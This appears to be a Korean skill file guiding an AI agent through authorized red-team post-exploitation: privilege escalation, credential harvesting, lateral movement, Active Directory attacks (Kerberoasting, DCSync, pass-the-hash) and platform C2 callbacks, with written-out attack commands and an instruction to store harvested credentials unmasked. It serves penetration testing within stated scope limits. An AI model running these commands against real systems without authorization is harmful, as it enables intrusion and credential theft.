---
name: redteam-ops
description: 초기 접근이나 사용 가능한 자격 증명을 확보한 뒤 후속 침투를 할 때 호출 — 권한 상승, 자격 증명 수집, 측면 이동, 도메인 내부 전문, 터널과 데이터 확보, 그리고 각 단계의 증거와 경계 규율. worker 의도가 "후속 침투/권한 상승/측면 이동/도메인/내부망"과 관련될 때 사용.
tags:
  cwe: [CWE-269, CWE-522, CWE-250, CWE-732]
  attack: [TA0004, TA0008, TA0006, TA0005, TA0010]
  class: [post-exploitation, privilege-escalation, lateral-movement, credential-access]
---

# 레드팀 후속 침투 방법론

## 경계와 금지 사항

- 승인 범위 안에서만 작업하고 【조작 제약】을 지킵니다. 단계마다 최소 검증만 하며, 대량 작업이나 파괴를 하지 않습니다.
- 업무 데이터를 삭제/변조하지 않습니다. 민감 데이터는 최소한만 확인하고(접근 가능함만 증명), 대량 내보내기, 보관, 외부 전송을 하지 않습니다.
- 권한 유지는 "시연 가능함"까지만 하고(기법과 조건을 설명하는 fact 하나 기록), 장기 백도어를 **실제로 배포하지 않습니다**.
- 모든 작업은 증거를 남겨야 하며(스크린샷/명령 출력/트래픽 ID), 자격 증명과 토큰은 **전문**을 fact에 기록합니다(축약 금지, 마스킹 금지 — 이후 측면 이동의 탄약입니다).

## 단계 0: 거점 안정화

1. 신원과 권한 확인: `whoami / id`, `whoami /priv`(Windows), `hostname`.
2. 네트워크 위치 확인: `ip addr` / `ifconfig` / `route print`로 도달 가능한 내부망 대역 표시(측면 이동할 가치가 있는 대역).
3. 방어 면 파악: EDR/백신이 있는지(`ps aux | grep -i defend`, Windows Defender 이벤트), 외부 통신이 제한되는지.
4. **먼저 fact 하나를 기록**해 "초기 접근 지점 + 신원 + 도달 가능 대역"을 남깁니다. 이후 의도가 이를 이어받습니다.

## 단계 1: 권한 상승

### Linux 요약
- `sudo -l`(GTFOBins 대조); `id`로 docker/lxd/disk 그룹 여부 확인;
- SUID: `find / -perm -4000 -type f 2>/dev/null`(GTFOBins 대조);
- 예약 작업: `cat /etc/crontab`, `ls -la /etc/cron.d/`, `crontab -l`(쓰기 가능한 스크립트 = 권한 상승);
- 쓰기 가능한 서비스 설정: `systemctl list-units --type=service` + `ls -la /etc/systemd/system/`;
- 커널/배포판 버전 → `search_vulns`로 로컬 권한 상승 CVE 조회(먼저 `uname -a`, `cat /etc/os-release`);
- 환경과 이력: `env`, `~/.bash_history`, `~/.ssh/`, `/etc/passwd` 쓰기 가능 여부;
- linpeas/pspy 활용(호스트 도구에 설치됨): `linpeas.sh` 출력을 증거 파일로 저장.

### Windows 요약
- `whoami /priv`: SeImpersonate/SeAssignPrimaryToken → Potato 계열; SeDebug → LSASS 인젝션;
- `whoami /groups`: 로컬 관리자/도메인 그룹 여부;
- 따옴표 없는 서비스 경로: `wmic service get name,pathname,startmode | findstr /i "auto"`;
- 예약 작업과 서비스 권한: `schtasks /query /fo LIST /v`, `accesschk.exe`;
- 저장된 자격 증명: `cmdkey /list`, 브라우저 설정, `Get-ChildItem -Recurse -Force $env:APPDATA`;
- 전면 점검은 winPEAS 사용(호스트 도구).

## 단계 2: 자격 증명 수집

- Linux: `/etc/shadow`(읽을 수 있을 때), 애플리케이션 설정(.env / config.php / application.yml / settings.py),
  SSH 개인 키, DB 연결 문자열, 클라우드 메타데이터(cloud 스킬 참조), CI/CD token;
- Windows: LSASS dump(권한 필요), SAM/SYSTEM, DPAPI, 그룹 정책 기본 설정 GPP;
- 자격 증명을 한 세트 얻을 때마다 **즉시 fact로 저장**(사용자명/비밀번호 또는 hash/출처 호스트/적용 서비스)하고, `auth_request`로
  검증 요청을 조립하거나(HTTP 측) `netexec`/`smbclient`로 검증합니다(SMB 측);
- **계정을 잠그지 마세요**: 잠금 정책을 파악하기 전에는 최대 2-3회만 시도하고, 도메인 계정 스프레이 전에 `net accounts`를 먼저 확인합니다.

## 단계 3: 측면 이동

1. 기존 자격 증명으로 직접 연결: SSH/RDP/SMB/WinRM/DB(먼저 `nmap -sV -p 22,445,3389,5985,1433`으로 열린 면 확인);
2. impacket: `psexec.py` / `wmiexec.py` / `smbexec.py` / `secretsdump.py`(명령 래퍼 포함);
3. Pass-the-hash / Pass-the-ticket: `impacket-wmiexec -hashes :<NTLM> user@host`;
4. 터널: `chisel`(HTTP 터널), `ligolo-ng`(TUN), `ssh -D`(socks5). 대상의 외부 통신이 허용하는 형태를 우선 선택;
5. 측면 스캔 좁히기: 귀속이 증명된 대역만 공략, `nmap -sT --top-ports 100 -iL ips.txt`;
6. 홉마다 provenance 기록: 어느 호스트에서, 어떤 자격 증명으로, 어느 호스트로 — 사실 체인에 고리가 하나라도 빠지면 보고서를 신뢰할 수 없습니다.

## 단계 4: Windows 도메인 환경 전문

- 열거: `net user /domain`, `net group "Domain Admins" /domain`, `Get-ADUser -Filter *`;
- Kerberoasting: `impacket-GetUserSPNs domain/user:pass -dc-ip <DC> -request` → hashcat -m 13100;
- AS-REP: `impacket-GetNPUsers domain/ -usersfile users.txt -no-pass -format hashcat`;
- DCSync: `impacket-secretsdump domain/admin:pass@dc`(Replicating Directory Changes 권한 필요);
- ADCS: `certipy find -u user@domain -p pass -dc-ip dc`(ESC1-ESC8 템플릿 오설정);
- 위임: `impacket-findDelegation`;
- 공격 경로 시각화에는 BloodHound를 선택적으로 사용(SharpHound 수집 → 분석)하고, 핵심 경로를 fact에 기록합니다.

## 단계 5: 데이터 확보와 목표 달성

- "무엇을 증명할지"를 먼저 정합니다: 관리 콘솔 권한/특정 데이터 읽기 가능/특정 API 제어 가능 — 최소 읽기로 증명하고 DB를 통째로 빼내지 않습니다;
- DB 읽기 전용 증명: `SELECT ... LIMIT 1`; 파일은 샘플 하나만 취합니다;
- 데이터를 읽을 때마다 `save_evidence`를 하고 source_url/파일명을 정확히 남깁니다;
- 내부망 측면 이동으로 확보한 **새 서비스/새 자산은 자산 저장소에 등록**하고(`insert_assets` / `add_task_scope`),
  미테스트 자산은 `list_untested_assets`로 다음 단계를 계획합니다.

## 콜백과 C2(플랫폼 내장, 직접 구축 금지)

- `listener_start`로 리스너를 띄우면 해석된 콜백 주소를 반환합니다. payload는 반환된 주소를 그대로 사용해 생성합니다;
- 콜백은 `listener_sessions`에 기록되며 세션마다 증거를 남깁니다. 공용망에 자체 C2를 **만들지 마세요**;
- 출구 형태는 플랫폼 C2 설정(direct / SSH 중계 / manual)을 따르고, 임의로 공용망 포트를 열지 않습니다.

## 증거와 실패 처리

- 실패도 fact로 기록해("X를 테스트했으나 Y 없음") 중복 시도와 보고서의 반복 서술을 막습니다;
- 권한 상승/측면 이동 시도가 차단되면(EDR/WAF/정책) → 차단 형태와 전제 조건을 기록하고, 반복해서 억지로 밀어붙이지 않습니다;
- confidence: 직접 본 것=observed, 추론=inferred. 추론을 finding 증거로 격상할 수 없습니다.
